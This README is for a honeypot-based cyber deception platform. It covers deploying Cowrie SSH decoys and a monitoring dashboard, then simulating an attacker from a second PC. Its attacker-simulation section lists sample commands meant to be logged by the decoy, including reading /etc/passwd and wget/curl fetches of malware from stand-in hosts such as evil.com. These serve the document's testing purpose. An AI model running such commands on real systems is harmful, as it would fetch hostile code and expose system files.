# 🛡️ CyberSentry V2 - Cyber Deception Platform

CyberSentry is a cyber deception platform that uses honeypots to detect, monitor, and contain attackers in real-time. It deploys decoy SSH servers (Cowrie honeypots) that appear as vulnerable systems, luring attackers while protecting your real infrastructure.

---

## 📋 Table of Contents

- [Overview](#overview)
- [Architecture](#architecture)
- [Prerequisites](#prerequisites)
- [Network Setup](#network-setup)
- [Installation & Setup](#installation--setup)
- [Running the Tool](#running-the-tool)
- [Testing the Honeypots (Attacker Simulation)](#testing-the-honeypots-attacker-simulation)
- [Dashboard Access](#dashboard-access)
- [Troubleshooting](#troubleshooting)
- [Stopping the Tool](#stopping-the-tool)

---

## 🔍 Overview

CyberSentry V2 consists of:

| Component | Description | Port |
|-----------|-------------|------|
| **Cowrie Honeypot 1** | SSH honeypot trap | `26022` |
| **Cowrie Honeypot 2** | SSH honeypot trap | `26023` |
| **Cowrie Honeypot 3** | SSH honeypot trap | `26024` |
| **Backend Server** | Node.js API & real-time event processing | `3001` |
| **Frontend Dashboard** | React-based monitoring UI | `8080` |

---

## 🏗️ Architecture

```
┌─────────────────────────────────────────────────────────────────┐
│                        VICTIM PC (Defender)                      │
│                     Running CyberSentry V2                       │
├─────────────────────────────────────────────────────────────────┤
│                                                                  │
│   ┌──────────────┐  ┌──────────────┐  ┌──────────────┐          │
│   │  Honeypot 1  │  │  Honeypot 2  │  │  Honeypot 3  │          │
│   │  Port 26022  │  │  Port 26023  │  │  Port 26024  │          │
│   └──────┬───────┘  └──────┬───────┘  └──────┬───────┘          │
│          │                 │                 │                   │
│          └────────────────┬┴─────────────────┘                   │
│                           │                                      │
│                    ┌──────▼──────┐                               │
│                    │   Backend   │◄──── Real-time Log Analysis   │
│                    │  Port 3001  │                               │
│                    └──────┬──────┘                               │
│                           │                                      │
│                    ┌──────▼──────┐                               │
│                    │  Frontend   │◄──── Dashboard UI             │
│                    │  Port 8080  │                               │
│                    └─────────────┘                               │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘
                              ▲
                              │ SSH Connection (Attack)
                              │
┌─────────────────────────────┴───────────────────────────────────┐
│                       INTRUDER PC (Attacker)                     │
│                  Same Network as Victim PC                       │
└─────────────────────────────────────────────────────────────────┘
```

---

## ⚙️ Prerequisites

### Required Software on Victim PC (Defender)

| Software | Version | Purpose | Download Link |
|----------|---------|---------|---------------|
| **Docker Desktop** | Latest | Container runtime | [docker.com/products/docker-desktop](https://www.docker.com/products/docker-desktop) |
| **Docker Compose** | v2.x+ | Multi-container orchestration | Included with Docker Desktop |
| **Node.js** | v18+ (LTS) | Backend runtime (for dev mode) | [nodejs.org](https://nodejs.org/) |
| **Git** | Latest | Clone repository | [git-scm.com](https://git-scm.com/) |

### Required Software on Intruder PC (Attacker)

| Software | Purpose |
|----------|---------|
| **SSH Client** | Connect to honeypots (built-in on Linux/macOS, use PuTTY or OpenSSH on Windows) |

### System Requirements

- **RAM**: Minimum 4GB (8GB recommended)
- **Storage**: 2GB free space
- **OS**: Windows 10/11, macOS, or Linux
- **Network**: Both PCs must be on the **same local network**

---

## 🌐 Network Setup

### Critical Requirement
> ⚠️ **IMPORTANT**: The **Intruder PC** and **Victim PC** must be on the **same network** (e.g., same WiFi, same LAN subnet).

### Step 1: Find Victim PC's IP Address

**On Windows (Victim PC):**
```powershell
ipconfig
```
Look for `IPv4 Address` under your active network adapter (e.g., `192.168.1.100`)

**On macOS/Linux (Victim PC):**
```bash
ifconfig
# or
ip addr show
```

### Step 2: Verify Network Connectivity

**From Intruder PC**, ping the Victim PC:
```bash
ping 192.168.1.100
```
Replace `192.168.1.100` with the Victim PC's actual IP address.

### Step 3: Firewall Configuration (Victim PC)

Ensure the following ports are open on the Victim PC's firewall:

| Port | Service |
|------|---------|
| `26022` | Honeypot 1 (SSH) |
| `26023` | Honeypot 2 (SSH) |
| `26024` | Honeypot 3 (SSH) |
| `3001` | Backend API |
| `8080` | Frontend Dashboard |

**Windows Firewall (Run as Administrator):**
```powershell
# Allow honeypot ports
netsh advfirewall firewall add rule name="CyberSentry Honeypot 1" dir=in action=allow protocol=tcp localport=26022
netsh advfirewall firewall add rule name="CyberSentry Honeypot 2" dir=in action=allow protocol=tcp localport=26023
netsh advfirewall firewall add rule name="CyberSentry Honeypot 3" dir=in action=allow protocol=tcp localport=26024
netsh advfirewall firewall add rule name="CyberSentry Backend" dir=in action=allow protocol=tcp localport=3001
netsh advfirewall firewall add rule name="CyberSentry Frontend" dir=in action=allow protocol=tcp localport=8080
```

---

## 📦 Installation & Setup

### Step 1: Clone the Repository

```bash
git clone https://github.com/your-repo/Cyber-Sentry-main.git
cd Cyber-Sentry-main/CYBERSENTRY.V2
```

### Step 2: Verify Docker is Running

```bash
docker --version
docker-compose --version
```

### Step 3: Create Required Log Directories

```bash
# On Windows (PowerShell)
mkdir -Force cowrie\log1, cowrie\log2, cowrie\log3

# On macOS/Linux
mkdir -p cowrie/log1 cowrie/log2 cowrie/log3
```

---

## 🚀 Running the Tool

### Method 1: Docker Compose (Recommended for Production)

Start all services with a single command:

```bash
docker-compose up --build
```

Or run in detached mode (background):

```bash
docker-compose up --build -d
```

**Expected Output:**
```
✔ Container cowrie1              Started
✔ Container cowrie2              Started
✔ Container cowrie3              Started
✔ Container cybersentry-backend  Started
✔ Container cybersentry-frontend Started
```

### Method 2: Development Mode (Frontend + Backend Separately)

**Terminal 1 - Start Backend:**
```bash
cd backend
npm install
npm run dev
```

**Terminal 2 - Start Frontend:**
```bash
npm install
npm run dev
```

**Terminal 3 - Start Honeypots (Docker):**
```bash
docker-compose up cowrie1 cowrie2 cowrie3
```

---

## 🎯 Testing the Honeypots (Attacker Simulation)

### From the Intruder PC

The Intruder PC simulates an attacker attempting to breach your "vulnerable" SSH servers.

> **Note**: Replace `<VICTIM_IP>` with the actual IP address of the Victim PC (e.g., `192.168.1.100`)

### Connect to Honeypot 1

```bash
ssh -p 26022 admin@<VICTIM_IP>
```

**Example:**
```bash
ssh -p 26022 admin@192.168.1.100
```

**Password:** `password123`

### Connect to Honeypot 2

```bash
ssh -p 26023 admin@<VICTIM_IP>
```

**Password:** `password123`

### Connect to Honeypot 3

```bash
ssh -p 26024 admin@<VICTIM_IP>
```

**Password:** `password123`

### What Happens During an Attack

1. The attacker connects to the honeypot
2. Cowrie logs all commands, keystrokes, and session data
3. Backend processes the logs in real-time
4. Frontend dashboard displays:
   - 🔴 **Live attack alerts**
   - 📊 **Attacker IP address**
   - ⌨️ **Commands executed by attacker**
   - 🕐 **Session timeline**

### Sample Attack Commands to Try

Once connected to the honeypot, try these commands (they will all be logged):

```bash
whoami
uname -a
cat /etc/passwd
ls -la /
wget http://malicious-site.com/malware.sh
curl http://evil.com/backdoor
sudo su
```

---

## 🖥️ Dashboard Access

### From Victim PC (Local)

Open your browser and navigate to:

```
http://localhost:8080
```

### From Any PC on the Network

```
http://<VICTIM_IP>:8080
```

**Example:**
```
http://192.168.1.100:8080
```

### Dashboard Features

| Feature | Description |
|---------|-------------|
| **Network Map** | Visual representation of honeypots and real servers |
| **Live Feed** | Real-time attack events and logs |
| **Threat Alerts** | Critical security notifications |
| **Attack Analytics** | Statistics and patterns from attacks |

---

## 🔧 Troubleshooting

### Common Issues

#### 1. Docker containers not starting
```bash
# Check container status
docker ps -a

# View container logs
docker logs cowrie1
docker logs cybersentry-backend
```

#### 2. Cannot connect to honeypot from Intruder PC
- Verify both PCs are on the same network
- Check firewall rules on Victim PC
- Confirm Docker is running
- Test with: `telnet <VICTIM_IP> 26022`

#### 3. Dashboard not loading
- Ensure port 8080 is not in use by another application
- Check backend is running: `curl http://localhost:3001/api/network`

#### 4. Logs not appearing in dashboard
- Verify Cowrie containers are running
- Check log file paths in `docker-compose.yml`
- Restart the backend: `docker-compose restart backend`

### View Real-time Logs

```bash
# All container logs
docker-compose logs -f

# Specific container logs
docker-compose logs -f cowrie1
docker-compose logs -f backend
```

---

## 🛑 Stopping the Tool

### Stop All Services

```bash
docker-compose down
```

### Stop and Remove All Data (Clean Reset)

```bash
docker-compose down -v --rmi all
```

### Remove Firewall Rules (Windows)

```powershell
netsh advfirewall firewall delete rule name="CyberSentry Honeypot 1"
netsh advfirewall firewall delete rule name="CyberSentry Honeypot 2"
netsh advfirewall firewall delete rule name="CyberSentry Honeypot 3"
netsh advfirewall firewall delete rule name="CyberSentry Backend"
netsh advfirewall firewall delete rule name="CyberSentry Frontend"
```

---

## 📚 Quick Reference

### Honeypot Credentials

| Username | Password |
|----------|----------|
| `admin` | `password123` |

### Port Reference

| Service | Port | SSH Command |
|---------|------|-------------|
| Honeypot 1 | `26022` | `ssh -p 26022 admin@<IP>` |
| Honeypot 2 | `26023` | `ssh -p 26023 admin@<IP>` |
| Honeypot 3 | `26024` | `ssh -p 26024 admin@<IP>` |
| Backend API | `3001` | `http://<IP>:3001` |
| Dashboard | `8080` | `http://<IP>:8080` |

---

## 🔒 Security Notice

> ⚠️ **WARNING**: This tool is intended for **educational and authorized security testing purposes only**. 
> 
> - Only deploy on networks you own or have explicit permission to test
> - Do not expose honeypots to the public internet without proper security measures
> - Monitor and rotate credentials regularly

---

## 📝 License

This project is for educational purposes. See LICENSE file for details.
